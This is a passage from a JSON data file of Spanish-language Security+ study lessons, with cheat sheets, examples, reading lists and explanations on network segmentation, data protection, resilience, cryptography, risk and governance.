        "OT en la LAN corporativa",
        "Aislar: DMZ o diodo de datos"
      ],
      [
        "Invitados + POS en la misma VLAN",
        "SSID/VLAN separados, falla PCI"
      ],
      [
        "WPA2 PSK compartido",
        "Credenciales 802.1X por usuario"
      ],
      [
        "IPS en línea desde el día uno",
        "Modo detección primero, luego bloqueo por etapas"
      ],
      [
        "DMZ → BD directo",
        "Niveles: web → app → BD solamente"
      ],
      [
        "Bastión",
        "MFA + cuenta por admin + grabación de sesiones"
      ],
      [
        "IPv6 no gestionado",
        "Gestionarlo o desactivarlo"
      ],
      [
        "Balizamiento DNS",
        "Forzar resolutores, inspeccionar"
      ],
      [
        "Este-oeste ciego",
        "Microsegmentación / cortafuegos de host"
      ]
    ],
    "examples": [
      {
        "code": "Internet -> [Cortafuegos de borde] -> DMZ: [WAF] -> servidores web\n                           -> [Cortafuegos interno] -> VLAN de app -> VLAN de BD\nIPS en línea entre el borde y la DMZ (bloquea)\nIDS en un puerto SPAN de la VLAN de BD (solo alertas)\nNAC en los switches de acceso (802.1X)",
        "explanation": "Los dispositivos en línea (cortafuegos, IPS, WAF) pueden bloquear; los sensores fuera de banda (IDS) solo ven copias. NAC decide quién entra a la red en primer lugar.",
        "title": "Ubicar los controles en una red"
      }
    ],
    "further_reading": [
      {
        "title": "NIST SP 800-41 Rev. 1: Guidelines on Firewalls and Firewall Policy",
        "url": "https://csrc.nist.gov/pubs/sp/800/41/r1/final"
      },
      {
        "title": "CISA Zero Trust Maturity Model",
        "url": "https://www.cisa.gov/zero-trust-maturity-model"
      },
      {
        "title": "NIST SP 800-207: Zero Trust Architecture",
        "url": "https://csrc.nist.gov/pubs/sp/800/207/final"
      }
    ],
    "learn": [
      {
        "body": [
          "La velocidad de movimiento lateral es una métrica de diseño de red: en una red plana, una laptop víctima de phishing se convierte en un compromiso del dominio. La segmentación por niveles — usuarios, servidores, gestión — con flujos impuestos por cortafuegos (firewall) convierte una brecha en un incidente contenido en lugar de una visita guiada.",
          "La microsegmentación baja hasta la carga de trabajo: políticas por host o por servicio para que un nivel web comprometido no pueda llegar directamente al nivel de base de datos. Cada capa llega solo a la siguiente; saltarse niveles es como las brechas se convierten en desastres.",
          "Las redes especiales reciben tratamiento especial: OT detrás de un límite, IoT en su propia VLAN sin ruta a la LAN, voz separada de los datos, invitados lejos de los sistemas de pago. Segmentación por función, no por optimismo."
        ],
        "heading": "La segmentación es el control del radio de impacto"
      },
      {
        "body": [
          "Las VPN confían en la red; la confianza cero verifica cada solicitud: identidad más postura del dispositivo, por aplicación, cada vez. Migrar el acceso remoto de concentradores a ZTNA reduce el radio de impacto de toda la red a la única aplicación.",
          "Los hosts bastión concentran privilegio y deben endurecerse en consecuencia: MFA, cuentas por administrador, grabación de sesiones, lista blanca de orígenes. El host de salto son las llaves del reino: trátalo como tal.",
          "NAC solo funciona cuando puede decir que no: el modo monitoreo para siempre es un tablero, no un control. Pilota en un segmento, define la política de excepciones y luego aplica por etapas."
        ],
        "heading": "Confianza cero y la muerte de la red confiable"
      },
      {
        "body": [
          "SD-WAN contra MPLS es modelo de amenazas más costo: una superposición cifrada con política central puede reemplazar circuitos privados, pero un SD-WAN sin cifrar es solo internet. El backhaul contra la salida local es la misma cuenta: la política debe seguir al tráfico, no al diagrama de 2010.",
          "Lo inalámbrico es una promesa de capa física: un WPA2-PSK compartido entre 200 personas no ofrece atribución y la rotación es brutal. El 802.1X empresarial con credenciales por usuario resuelve ambas cosas, y los puntos de acceso falsos se encuentran con WIDS, no por suerte.",
          "Inspecciona donde importa: IDS en modo detección primero antes del bloqueo en línea, captura de paquetes o datos de flujo en el borde, DNS forzado por tus resolutores. Los registros del cortafuegos son el diario del portero; el análisis forense necesita el tráfico real."
        ],
        "heading": "Decisiones de diseño con precio"
      }
    ],
    "overview": [
      "La arquitectura de red es la disciplina de decidir qué puede llegar a qué, y demostrarlo. Cada escenario de esta lección es una decisión de diseño con mucho en juego: el /16 plano que dejó a un atacante llegar a los controladores de dominio en 40 minutos, el proveedor que recibió una VPN de túnel completo para una sola base de datos, la red OT alcanzable desde la mesa de ayuda por comodidad.",
      "Esta lección cubre segmentación y microsegmentación, confianza cero (zero trust) y ZTNA, opciones de SD-WAN y SASE, endurecimiento inalámbrico, límites de OT y los puntos de inspección que hacen posible el análisis forense. Si los mazos de trivia te enseñaron los componentes, estos escenarios te enseñan las compensaciones."
    ]
  },
  "secplus-dataprotect-scenarios": {
    "cheatSheet": [
      [
        "Sin clasificación",
        "Los controles son adivinanzas"
      ],
      [
        "Datos personales en registros a un proveedor",
        "Enmascarar/tokenizar en el límite"
      ],
      [
        "TLS 1.0 negociado",
        "El atacante elige lo más débil: desactivar"
      ],
      [
        "Claves en configuración",
        "KMS/HSM + auditoría + rotación"
      ],
      [
        "Laptop robada",
        "FDE + borrado MDM = pérdida de hardware"
      ],
      [
        "Almacenamiento de tarjetas",
        "Tokenizar: nunca tener el PAN"
      ],
      [
        "La DLP bloquea el trabajo real",
        "Ajustar por contexto, ofrecer rutas"
      ],
      [
        "Claves viejas",
        "Rotación programada y automatizada"
      ],
      [
        "Cintas fuera del sitio",
        "Cifrar antes de que salgan"
      ],
      [
        "Discos dados de baja",
        "NIST 800-88: clear/purge/destroy"
      ],
      [
        "Vencimiento de certificados",
        "Automatizar con ACME"
      ],
      [
        "Contraseñas MD5",
        "Argon2/bcrypt/scrypt + sal"
      ]
    ],
    "examples": [
      {
        "code": "Necesidad                                    Método\n-------------------------------------------  ----------------------\nLos analistas necesitan tendencias, no identidades Anonimización / agregación\nSoporte ve solo los últimos 4 dígitos de la tarjeta Enmascaramiento\nEl sistema de pedidos no debe guardar tarjetas Tokenización\nLa laptop puede ser robada                   Cifrado de disco completo\nLos archivos que salen por correo deben captarse DLP",
        "explanation": "Elige el método según el caso de uso: el enmascaramiento oculta datos al mostrarlos, la tokenización los retira de un sistema, el cifrado los protege donde se almacenan.",
        "title": "Elegir un método de protección de datos"
      }
    ],
    "further_reading": [
      {
        "title": "NIST SP 800-88 Rev. 1: Guidelines for Media Sanitization",
        "url": "https://csrc.nist.gov/pubs/sp/800/88/r1/final"
      },
      {
        "title": "GDPR full text",
        "url": "https://gdpr-info.eu/"
      },
      {
        "title": "Microsoft Purview data loss prevention",
        "url": "https://learn.microsoft.com/en-us/purview/dlp-learn-about-dlp"
      }
    ],
    "learn": [
      {
        "body": [
          "Los controles siguen a la clasificación: público, interno, confidencial, restringido, cada uno con reglas de manejo. Sin clases, cada archivo recibe el mismo trato, lo que significa que las joyas de la corona reciben el mismo trato que el menú del comedor.",
          "Los registros, los respaldos y la analítica heredan la sensibilidad: datos personales (PII) en registros enviados a un proveedor son datos personales en el proveedor. Limpia, enmascara o tokeniza en el límite: la clasificación de los datos viaja con ellos.",
          "La retención es un calendario con un proceso de retención legal (legal hold), no un sentimiento: guarda lo que la ley y el negocio exigen, elimina el resto de forma defendible. Cada byte retenido es descubrible y violable."
        ],
        "heading": "Clasificar primero, proteger después"
      },
      {
        "body": [
          "El cifrado sin protección de claves es decoración: las claves pertenecen a un KMS o un HSM con controles de acceso y auditoría, nunca a archivos de configuración junto a los datos. La rotación debe programarse y automatizarse: claves de cinco años son un riesgo permanente.",
          "TLS se negocia, así que el servidor debe retirar las opciones débiles: TLS 1.0/1.1 y 3DES salen, por etapas con monitoreo de compatibilidad. Los atacantes eligen el cifrado más débil que todavía ofreces.",
          "Los certificados son un ciclo de vida, no una compra: automatiza la emisión y la renovación, o expiran a las 3 a. m. en un feriado. Los certificados autofirmados entrenan a los usuarios a hacer clic a través de las advertencias: emite desde una CA confiable."
        ],
        "heading": "El cifrado es gestión de claves"
      },
      {
        "body": [
          "Una DLP que bloquea el trabajo legítimo enseña a eludirla: ajusta por clasificación y contexto del usuario, ofrece rutas aprobadas, y el control se obedece en lugar de eludirse. Una DLP tosca es solo una sugerencia con pasos extra.",
          "La tokenización supera al cifrado para datos de tarjeta almacenados: sin PAN en tus sistemas, sin PAN en tu alcance. El enmascaramiento conserva el formato para mostrar; la anonimización elimina la vinculabilidad para la analítica: elige según si el valor debe volver.",
          "Los endpoints y el papel también son datos: cifrado de disco completo más borrado remoto por MDM para la laptop robada, impresión liberada con credencial para los datos personales en la impresora compartida, USB bloqueado por defecto con unidades cifradas aprobadas."
        ],
        "heading": "DLP, tokens y la capa humana"
      }
    ],
    "overview": [
      "La protección de datos es la disciplina de tratar los datos según lo que valen: primero la clasificación, luego el cifrado, las claves y la DLP que siguen a la clasificación en lugar de pelear con el negocio. Los escenarios de esta lección son las decisiones que determinan si una laptop perdida es un gasto de hardware o una notificación de brecha.",
      "Esta lección cubre el manejo guiado por la clasificación, opciones de cifrado y gestión de claves, el ciclo de vida de TLS y los certificados, el ajuste de DLP, la tokenización contra el enmascaramiento, y el fin de vida de los datos: retención, sanitización y el papel en el que nadie piensa."
    ]
  },
  "secplus-resilience-scenarios": {
    "cheatSheet": [
      [
        "3-2-1",
        "3 copias, 2 medios, 1 fuera del sitio"
      ],
      [
        "Ransomware + respaldos",
        "Solo copias inmutables/fuera de línea"
      ],
      [
        "Restauración no probada",
        "Una oración, no un plan"
      ],
      [
        "RPO 1 h",
        "Se requieren respaldos subhorarios"
      ],
      [
        "Sitio frío + RTO 2 h",
        "Ficción: usa tibio/caliente"
      ],
      [
        "Generador",
        "Pruebas de carga mensuales"
      ],
      [
        "UPS contra generador",
        "Puentea la brecha con margen"
      ],
      [
        "ISP/balanceador/maestro único",
        "Punto único de falla"
      ],
      [
        "Instantáneas",
        "No son respaldos: mismo destino"
      ],
      [
        "Conmutación DNS",
        "Baja los TTL antes del corte"
      ],
      [
        "Factor bus de uno",
        "Capacitación cruzada + runbooks"
      ],
      [
        "Causa raíz repetida",
        "Proceso de post-mortem roto"
      ]
    ],
    "examples": [
      {
        "code": "Dom. completo, lun.-sáb. respaldos, falla el jueves\n\nIncremental: restaurar dom. completo + lun. + mar. + mié. (4 juegos, respaldos rápidos)\nDiferencial: restaurar dom. completo + mié.               (2 juegos, restauración rápida)\n\n3-2-1: 3 copias, 2 tipos de medios, 1 fuera del sitio (una copia fuera de línea/inmutable)",
        "explanation": "Los incrementales copian cambios desde el último respaldo de cualquier tipo; los diferenciales copian cambios desde el último completo. La compensación es tiempo de respaldo contra tiempo de restauración.",
        "title": "Tipos de respaldo y pasos de restauración"
      }
    ],
    "further_reading": [
      {
        "title": "NIST SP 800-34 Rev. 1: Contingency Planning Guide",
        "url": "https://csrc.nist.gov/pubs/sp/800/34/r1/final"
      },
      {
        "title": "NIST SP 800-184: Guide for Cybersecurity Event Recovery",
        "url": "https://csrc.nist.gov/pubs/sp/800/184/final"
      },
      {
        "title": "NIST SP 800-53 Rev. 5: Security and Privacy Controls",
        "url": "https://csrc.nist.gov/pubs/sp/800/53/r5/upd1/final"
      }
    ],
    "learn": [
      {
        "body": [
          "3-2-1 es el piso: tres copias, dos medios, una fuera del sitio. Un respaldo que comparte el destino de producción — misma SAN, misma cuenta, mismo edificio — es una copia, no un plan de recuperación. Fuera del sitio significa otra zona de riesgo.",
          "El ransomware caza los respaldos primero: las copias en línea y escribibles mueren la misma noche que producción. La inmutabilidad — Object Lock, air gaps, cinta fuera de línea — pone la recuperación fuera del alcance del atacante.",
          "Un respaldo sin restauración probada es una oración: las pruebas de restauración programadas demuestran la lectura, no solo la escritura. La corrupción, las claves faltantes y los procedimientos equivocados solo aparecen cuando realmente restauras."
        ],
        "heading": "Los respaldos deben sobrevivir al desastre"
      },
      {
        "body": [
          "RTO y RPO no son aspiraciones: dimensionan la arquitectura. Un RPO de una hora necesita respaldos subhorarios; un RTO de dos horas no puede cumplirse con un sitio frío. Cada diseño de resiliencia parte de estos dos números.",
          "Los tipos de sitio siguen al RTO: caliente está funcionando, tibio está listo, frío es un edificio. Cuanto más barato el sitio, más larga la recuperación: ajusta el sitio al número que el negocio firmó, no al presupuesto que hubieras querido.",
          "La alta disponibilidad es matemática, no marketing: servidores únicos, ISP únicos, balanceadores únicos y maestros únicos son todos puntos únicos de falla. Los nueves los entrega la redundancia, no el optimismo."
        ],
        "heading": "RTO y RPO son requisitos de arquitectura"
      },
      {
        "body": [
          "Los planes se pudren: el personal se va, los sistemas migran, los proveedores cambian. Los ejercicios de mesa pasan a simulaciones y luego a conmutaciones completas con una cadencia: un plan no probado describe un mundo que ya no existe.",
          "La energía es una cadena: el UPS puentea exactamente el tiempo de arranque del generador más un margen, y los generadores deben probarse bajo carga real. La cadena es tan fuerte como su eslabón no probado.",
          "Los cambios necesitan planes de reversión y los incidentes responsables: cada cambio sale con una reversión probada, cada acción del post-mortem recibe un responsable y una fecha límite. Las causas raíz repetidas son una falla de gestión con disfraz técnico."
        ],
        "heading": "Probar todo, documentar el orden"
      }
    ],
    "overview": [
      "La resiliencia es la disciplina de suponer la falla y ser aburrido con la recuperación: respaldos que sobreviven al compromiso, sitios que coinciden con el RTO y planes que se han probado en lugar de admirarse. Cada escenario de esta lección es una decisión de recuperación: la noche en que el ransomware encontró los respaldos en línea, el generador nunca probado bajo carga, el plan de DR escrito para un centro de datos que ya no existe.",
      "Esta lección cubre la regla 3-2-1 y los respaldos inmutables, RTO/RPO como requisitos de arquitectura, tipos de sitios, alta disponibilidad, energía y la cadencia de pruebas que convierte planes en capacidad."
    ]
  },
  "secplus-concepts-scenarios": {
    "cheatSheet": [
      [
        "Primer paso de confianza cero",
        "Identidad fuerte (MFA) antes de tocar la red"
      ],
      [
        "Naturalezas de controles",
        "Técnico, administrativo/gerencial, físico"
      ],
      [
        "Funciones de controles",
        "Preventivo, detectivo, correctivo (+ disuasorio, directivo, compensatorio)"
      ],
      [
        "AAA",
        "Autenticación, autorización, registro: las tres patas"
      ],
      [
        "Denegación implícita",
        "Denegar por defecto; permisos explícitos y documentados"
      ],
      [
        "Separación de funciones",
        "Nadie crea y libera solo"
      ],
      [
        "Vacaciones obligatorias",
        "Control detectivo contra el fraude"
      ],
      [
        "Doble control",
        "Regla de dos personas; sin anulaciones unilaterales"
      ],
      [
        "Defensa en profundidad",
        "Capas distintas, no cajas duplicadas"
      ],
      [
        "Seguridad por oscuridad",
        "Nunca un control principal"
      ],
      [
        "Engaño",
        "Honeytokens donde ningún usuario legítimo va"
      ],
      [
        "Propietario de datos",
        "El negocio clasifica; TI implementa"
      ]
    ],
    "examples": [
      {
        "code": "Solicitud: laptop de contratista -> app de RR. HH.\nEl motor de políticas revisa:\n  identidad     verificada con MFA, rol contratista\n  dispositivo   ¿gestionado? NO\n  ubicación     país inusual\n  recurso       app de RR. HH. = sensible\nDecisión (punto de aplicación): denegar; ofrecer acceso VDI en su lugar",
        "explanation": "La confianza cero evalúa cada solicitud por identidad, postura del dispositivo y contexto, no por si el usuario está «dentro» de la red.",
        "title": "Decisión de acceso de confianza cero"
      }
    ],
    "further_reading": [
      {
        "title": "NIST Cybersecurity Framework",
        "url": "https://www.nist.gov/cyberframework"
      },
      {
        "title": "CompTIA Security+ Certification",
        "url": "https://www.comptia.org/en-us/certifications/security/"
      },
      {
        "title": "ISO/IEC 27001 — Information security management",
        "url": "https://www.iso.org/standard/27001"
      }
    ],
    "learn": [
      {
        "body": [
          "La confianza cero supone la brecha y verifica explícitamente: la identidad se convierte en el perímetro. La migración más defendible empieza con identidad fuerte (MFA en todas partes) antes de rediseñar redes.",
          "La microsegmentación, la validación continua y el acceso de privilegio mínimo son las palancas de implementación. Empieza por las joyas de la corona: no intentes segmentarlo todo el primer día."
        ],
        "heading": "Confianza cero en la práctica"
      },
      {
        "body": [
          "Los controles se clasifican por naturaleza — técnico, administrativo (gerencial), físico — y por función: preventivo detiene, detectivo encuentra, correctivo arregla, más disuasorio, directivo y compensatorio. El análisis de brechas debe cubrir todos los tipos.",
          "Cuando el control ideal es imposible (sistemas heredados, presupuesto), los controles compensatorios reducen el riesgo a un nivel aceptable y documentado: aislar más monitorear."
        ],
        "heading": "Categorías y funciones de controles"
      },
      {
        "body": [
          "La separación de funciones, las vacaciones obligatorias, el doble control y la rotación de puestos son controles detectivos y preventivos contra el fraude y la dependencia de una sola persona.",
          "Los controles físicos fallan en la puerta más débil: los lectores de credencial no significan nada junto a una puerta lateral trabada abierta. Cada entrada es el perímetro."
        ],
        "heading": "Controles de personas y físicos"
      },
      {
        "body": [
          "Las preguntas de conceptos en forma de escenario suelen ocultar el principio detrás de una historia de negocio. Un hospital quiere que los médicos vean registros solo mientras tratan a un paciente: eso es privilegio mínimo con contexto, a menudo control de acceso basado en atributos. Un pago necesita dos personas que aprueben: separación de funciones. Un guardia revisa credenciales y una cámara graba la puerta: un control preventivo respaldado por uno detectivo.",
          "Determina qué principio prueba la historia antes de leer las opciones. Luego elimina respuestas que son enunciados verdaderos pero resuelven otro problema. Cuando dos opciones encajan, prefiere la que ataca la causa raíz, como retirar el acceso permanente, sobre la que solo detecta el abuso después."
        ],
        "heading": "Leer un escenario de conceptos"
      }
    ],
    "overview": [
      "Los conceptos generales de seguridad son el vocabulario de cada decisión de seguridad: confianza cero, categorías de controles, AAA, defensa en profundidad. El examen prueba si puedes aplicarlos a situaciones reales desordenadas, no solo recitarlos.",
      "Esta lección cubre decisiones de migración a confianza cero, clasificación de controles por tipo y función, AAA en diseños reales, y los controles humanos y físicos que rodean la tecnología."
    ]
  },
  "secplus-crypto-scenarios": {
    "cheatSheet": [
      [
        "Cifrado en masa",
        "AES-256 (simétrico); RSA solo para claves"
      ],
      [
        "Almacenamiento de contraseñas",
        "bcrypt/Argon2/scrypt: lento, con sal"
      ],
      [
        "Acuerdo de clave, sin secreto previo",
        "ECDHE con autenticación"
      ],
      [
        "Integridad + autenticidad",
        "HMAC, no hash simple"
      ],
      [
        "Vencimiento de certificados",
        "Automatizar (ACME) + alertas"
      ],
      [
        "Riesgo del comodín",
        "Una clave comprometida afecta todos los subdominios"
      ],
      [
        "Autofirmado en producción",
        "Despliega una CA interna en su lugar"
      ],
      [
        "Recuperación de claves",
        "Depósito M-of-N"
      ],
      [
        "CBC sin MAC",
        "Cebo de oráculo de padding; usa AES-GCM"
      ],
      [
        "DH no autenticado",
        "MITM trivial; autentícalo"
      ],
      [
        "Secretos",
        "Bóveda + inyección en tiempo de ejecución, nunca en repos"
      ],
      [
        "Postura cuántica",
        "Agilidad criptográfica + inventario"
      ]
    ],
    "examples": [
      {
        "code": "$ openssl s_client -connect example.com:443 -servername example.com </dev/null \\\n  | openssl x509 -noout -subject -issuer -dates -ext subjectAltName\nsubject=CN=example.com\nissuer=C=US, O=Let's Encrypt, CN=R11\nnotAfter=Mar  3 12:00:00 2027 GMT\nX509v3 Subject Alternative Name: DNS:example.com, DNS:www.example.com",
        "explanation": "Los navegadores comparan el nombre de host con la lista SAN, revisan las fechas y encadenan el emisor a una raíz confiable. Una discrepancia o fecha vencida dispara una advertencia.",
        "title": "Inspeccionar un certificado"
      }
    ],
    "further_reading": [
      {
        "title": "RFC 8446: The Transport Layer Security (TLS) Protocol Version 1.3",
        "url": "https://www.rfc-editor.org/info/rfc8446/"
      },
      {
        "title": "RFC 5280: Internet X.509 Public Key Infrastructure Certificate and CRL Profile",
        "url": "https://www.rfc-editor.org/info/rfc5280/"
      },
      {
        "title": "OWASP — Cryptographic Storage Cheat Sheet",
        "url": "https://cheatsheetseries.owasp.org/cheatsheets/Cryptographic_Storage_Cheat_Sheet.html"
      }
    ],
    "learn": [
      {
        "body": [
          "Ajusta la herramienta al trabajo: TLS 1.2+ para datos en tránsito, AES-256 para datos en masa en reposo, cripto asimétrica para intercambio de claves y firmas. El cifrado híbrido — clave de datos simétrica envuelta asimétricamente — es el patrón estándar.",
          "Las contraseñas necesitan hashing lento, con sal y exigente en memoria (bcrypt, Argon2, scrypt). Los hash rápidos como SHA-256 están hechos para los atacantes. Los tokens necesitan imprevisibilidad de un CSPRNG, no hashing."
        ],
        "heading": "Elegir el mecanismo correcto"
      },
      {
        "body": [
          "Los certificados vencen: automatiza emisión y renovación (ACME) con alertas. Los comodín cambian simplicidad por radio de impacto; los certificados SAN sirven para nombres distintos. Los autofirmados en producción entrenan a los usuarios a hacer clic a través de advertencias.",
          "La revocación necesita una historia que funcione: OCSP stapling da a los clientes prueba fresca sin consultas por usuario. Monitorea los registros de Certificate Transparency en busca de certificados mal emitidos para tus dominios."
        ],
        "heading": "PKI que sobrevive a la realidad"
      },
      {
        "body": [
          "La recuperación de claves debe sobrevivir a la salida y al compromiso: el depósito M-of-N significa que ningún custodio único puede abusar de las claves ni perderlas. Rota según calendario y según eventos (salidas, sospecha de compromiso).",
          "La agilidad criptográfica — saber dónde se usa cada algoritmo y poder cambiarlo — es la respuesta defendible ante lo cuántico y el próximo cifrado roto. Primero el inventario, nunca el pánico."
        ],
        "heading": "Claves, recuperación y agilidad"
      },
      {
        "body": [
          "Varios distractores aparecen una y otra vez. El hashing no es cifrado: no puedes recuperar datos de un hash, así que «hashea los números de tarjeta para que soporte pueda leerlos» está mal. La codificación como Base64 no da confidencialidad alguna. Cifrar con tu clave privada no mantiene secreto un mensaje; prueba autoría, que es lo que hace una firma.",
          "Vigila también el manejo de claves. Guardar la clave de cifrado junto a los datos cifrados, incrustarla en el código o usar una clave para cada cliente derrota algoritmos fuertes. La mejor respuesta suele implicar un servicio de gestión de claves o un HSM, claves separadas por propósito, rotación, y acceso a las claves registrado y restringido."
        ],
        "heading": "Trampas criptográficas comunes en escenarios"
      }
    ],
    "overview": [
      "Las decisiones criptográficas aparecen en todas partes: cómo se mueven los datos, cómo se guardan las contraseñas, cómo se prueban las identidades. El examen prueba el criterio — elegir el mecanismo correcto para la situación — más que las matemáticas.",
      "Esta lección cubre opciones de protocolos y algoritmos, fallas del ciclo de vida PKI, gestión y recuperación de claves, y el lado operativo de la cripto: rotación, revocación y agilidad."
    ]
  },
  "secplus-risk-scenarios": {
    "cheatSheet": [
      [
        "ALE",
        "SLE × ARO"
      ],
      [
        "Control justificado cuando",
        "Costo < reducción de ALE"
      ],
      [
        "Inherente contra residual",
        "Antes contra después de los controles"
      ],
      [
        "Tratamientos del riesgo",
        "Mitigar, transferir, aceptar, evitar"
      ],
      [
        "Transferencia",
        "Mueve el costo, no la responsabilidad"
      ],
      [
        "Aceptación",
        "Firmada, propietario nombrado, fecha de vencimiento"
      ],
      [
        "KRI",
        "Métrica de alerta temprana con umbral"
      ],
      [
        "Propietario del riesgo",
        "Jefe de negocio con presupuesto"
      ],
      [
        "Agregación",
        "Bajos correlacionados pueden igualar un alto"
      ],
      [
        "Cadencia del registro",
        "Trimestral + tras cambios mayores"
      ],
      [
        "Apetito contra tolerancia",
        "Cuánto riesgo contra varianza aceptable"
      ],
      [
        "Evitación",
        "Retira lo que no puedes defender"
      ]
    ],
    "examples": [
      {
        "code": "Situación                                              Respuesta\n-----------------------------------------------------  ---------\nComprar seguro cibernético para costos de brecha       Transferir\nDejar de ofrecer el servicio heredado riesgoso         Evitar\nAgregar MFA para reducir la toma de cuentas            Mitigar\nRiesgo bajo, el control cuesta más que la pérdida      Aceptar",
        "explanation": "Cada respuesta es una decisión de negocio. La aceptación debe documentarse y tener dueño; ignorar un riesgo no es aceptarlo.",
        "title": "Elegir la respuesta al riesgo"
      }
    ],
    "further_reading": [
      {
        "title": "NIST SP 800-30 Rev. 1: Guide for Conducting Risk Assessments",
        "url": "https://csrc.nist.gov/pubs/sp/800/30/r1/final"
      },
      {
        "title": "NIST Risk Management Framework (RMF)",
        "url": "https://csrc.nist.gov/projects/risk-management"
      },
      {
        "title": "FAIR Institute — Factor Analysis of Information Risk",
        "url": "https://www.fairinstitute.org/"
      }
    ],
    "learn": [
      {
        "body": [
          "ALE = SLE × ARO. Un control se justifica cuando su costo es menor que la reducción de ALE que entrega. Haz los números antes de que el precio de etiqueta decida por ti.",
          "El análisis cuantitativo habla a las juntas en dólares; el cualitativo (rojo/amarillo/verde) es más rápido para triaje. Usa cada uno donde encaja, y agrega riesgos bajos correlacionados en un mismo activo, porque tres bajos pueden igualar un alto."
        ],
        "heading": "Las cuentas que deciden"
      },
      {
        "body": [
          "Los propietarios de riesgo son propietarios de negocio con autoridad presupuestaria: los riesgos sin dueño son riesgos no gestionados. Los cuatro tratamientos: mitigar, transferir (seguro, externalización), aceptar (firmado, limitado en el tiempo), evitar (retirar el activo).",
          "La aceptación es formal: propietario nombrado, controles compensatorios, fecha de vencimiento. Transferir mueve el impacto financiero, nunca la responsabilidad: la brecha sigue siendo tuya."
        ],
        "heading": "Poseer y tratar el riesgo"
      },
      {
        "body": [
          "Los registros de riesgos se revisan trimestralmente y después de cambios mayores, alimentados por inteligencia de amenazas y pruebas de controles: evaluación continua, no ritual anual.",
          "Sigue el tiempo de remediación por severidad con escalamiento. Nuevas regulaciones, brechas de proveedores y hallazgos de persona clave fluyen al mismo registro."
        ],
        "heading": "Mantener vivo el riesgo"
      },
      {
        "body": [
          "Una flota de 500 laptops pierde unas 10 laptops al año. Cada laptop perdida con datos sin cifrar podría costar $40,000 en notificación de brecha y respuesta, así que la expectativa de pérdida única (SLE) es $40,000, la tasa anualizada de ocurrencia (ARO) es 10, y la expectativa de pérdida anualizada (ALE) es $400,000. El cifrado de disco completo cuesta $15,000 al año en licencias y soporte y reduce el costo esperado de brecha de una laptop perdida a casi cero.",
          "El control está claramente justificado: elimina la mayor parte de una pérdida anual esperada de $400,000 por $15,000. El riesgo residual es el costo del hardware y la pequeña probabilidad de que roben una laptop desbloqueada, lo que la gerencia puede aceptar y registrar. Las preguntas de escenario premian exactamente esta cadena: calcula el ALE, compáralo con el costo del control y nombra la respuesta."
        ],
        "heading": "Una decisión de riesgo trabajada"
      }
    ],
    "overview": [
      "La gestión de riesgos convierte la seguridad en lenguaje de negocio: dólares, probabilidades y decisiones. El examen prueba si puedes hacer las cuentas y luego tomar la decisión: aceptar, mitigar, transferir o evitar.",
      "Esta lección cubre análisis cuantitativo (SLE, ALE, ARO), triaje cualitativo, propiedad y registros de riesgos, y la economía de los controles."
    ]
  },
  "secplus-governance-scenarios": {
    "cheatSheet": [
      [
        "Política / estándar / procedimiento",
        "Requisito / regla específica / pasos"
      ],
      [
        "Auditoría externa contra interna",
        "Partes que confían contra gerencia"
      ],
      [
        "Buena evidencia",
        "A prueba de manipulación, generada por la herramienta"
      ],
      [
        "Activador GDPR",
        "Titulares de datos de la UE, estés donde estés"
      ],
      [
        "Reloj de brecha",
        "Empieza al tomar conciencia (72 h GDPR)"
      ],
      [
        "HIPAA",
        "PHI + BAA firmados en toda la cadena"
      ],
      [
        "Recorte de alcance PCI",
        "Tokenización / P2PE"
      ],
      [
        "SOC 2 Type II",
        "Eficacia operativa a lo largo del tiempo"
      ],
      [
        "Minimización de datos",
        "Recoge solo lo que el propósito necesita"
      ],
      [
        "Limitación de propósito",
        "Sin reutilización silenciosa"
      ],
      [
        "Responsable contra encargado",
        "Decide por qué contra maneja cómo"
      ],
      [
        "Cumplimiento",
        "Piso, no techo"
      ]
    ],
    "examples": [
      {
        "code": "Rol               Ejemplo               Responsabilidad\n----------------  --------------------  ------------------------------------\nPropietario       VP de Ventas          clasifica datos, aprueba acceso\nCustodio          Equipo DBA            respaldos, cifrado, aplica controles\nAdministrador     Líder de datos CRM    calidad y metadatos\nResponsable       La empresa (GDPR)     decide por qué y cómo se procesa\nEncargado         Proveedor de nómina   procesa en nombre del responsable",
        "explanation": "La responsabilidad recae en el propietario y el responsable; custodios y encargados ejecutan sus instrucciones.",
        "title": "Roles en el gobierno de datos"
      }
    ],
    "further_reading": [
      {
        "title": "GDPR full text",
        "url": "https://gdpr-info.eu/"
      },
      {
        "title": "EU data protection law overview",
        "url": "https://commission.europa.eu/law/law-topic/data-protection_en"
      },
      {
        "title": "NIST SP 800-53 Rev. 5: Security and Privacy Controls",
        "url": "https://csrc.nist.gov/pubs/sp/800/53/r5/upd1/final"
      }
    ],
    "learn": [
      {
        "body": [
          "La política enuncia el requisito (aprobado por la dirección), los estándares nombran las reglas específicas, los procedimientos dan los pasos. Las auditorías necesitan alcance preciso — sistemas, período, criterios — y evidencia a prueba de manipulación, no capturas de pantalla.",
          "Las auditorías externas sirven a las partes que confían en ellas (SOC 2 Type II para acuerdos empresariales); la auditoría interna sirve a la preparación de la gerencia. Responde a los hallazgos con planes de remediación con responsable y fecha."
        ],
        "heading": "Políticas, auditorías, evidencia"
      },
      {
        "body": [
          "La aplicabilidad sigue a los datos: residentes de la UE activan el GDPR, registros de pacientes activan HIPAA con BAA, datos de tarjeta activan PCI DSS. Reduce el alcance primero: la tokenización puede hacer desaparecer la mayor parte de PCI.",
          "Los relojes de brecha empiezan al tomar conciencia: el GDPR da 72 horas, por eso los runbooks de notificación preasignan responsables y plantillas."
        ],
        "heading": "Regulaciones en contexto"
      },
      {
        "body": [
          "La minimización de datos y la limitación de propósito son los valores por defecto de privacidad: recoge solo lo que el propósito necesita, úsalo solo para ese propósito. El responsable decide el porqué, el encargado maneja el cómo: el DPA debe reflejar la realidad.",
          "Pasar auditorías es necesario pero no suficiente: sigue endureciendo más allá de la lista de verificación, porque los auditores muestrean y los atacantes no."
        ],
        "heading": "Privacidad y el techo"
      },
      {
        "body": [
          "Los auditores prueban si un control operó, no si un documento lo describe. Una política de contraseñas es un diseño; una exportación de configuración que muestra los ajustes impuestos, más una muestra de cuentas probadas contra ella, es evidencia. Una política de revisión de accesos es un diseño; registros de revisión firmados de cada trimestre, con cuentas eliminadas rastreadas hasta tickets, son evidencia.",
          "La buena evidencia tiene fecha, está completa para el período, la produce el sistema en lugar de teclearse a mano y es rastreable hasta el control que respalda. Las respuestas de escenario que ofrecen «mostrar la política al auditor» o «que el gerente confirme verbalmente» son débiles; las que producen registros generados por el sistema para el período de auditoría son fuertes."
        ],
        "heading": "Evidencia que satisface a un auditor"
      }
    ],
    "overview": [
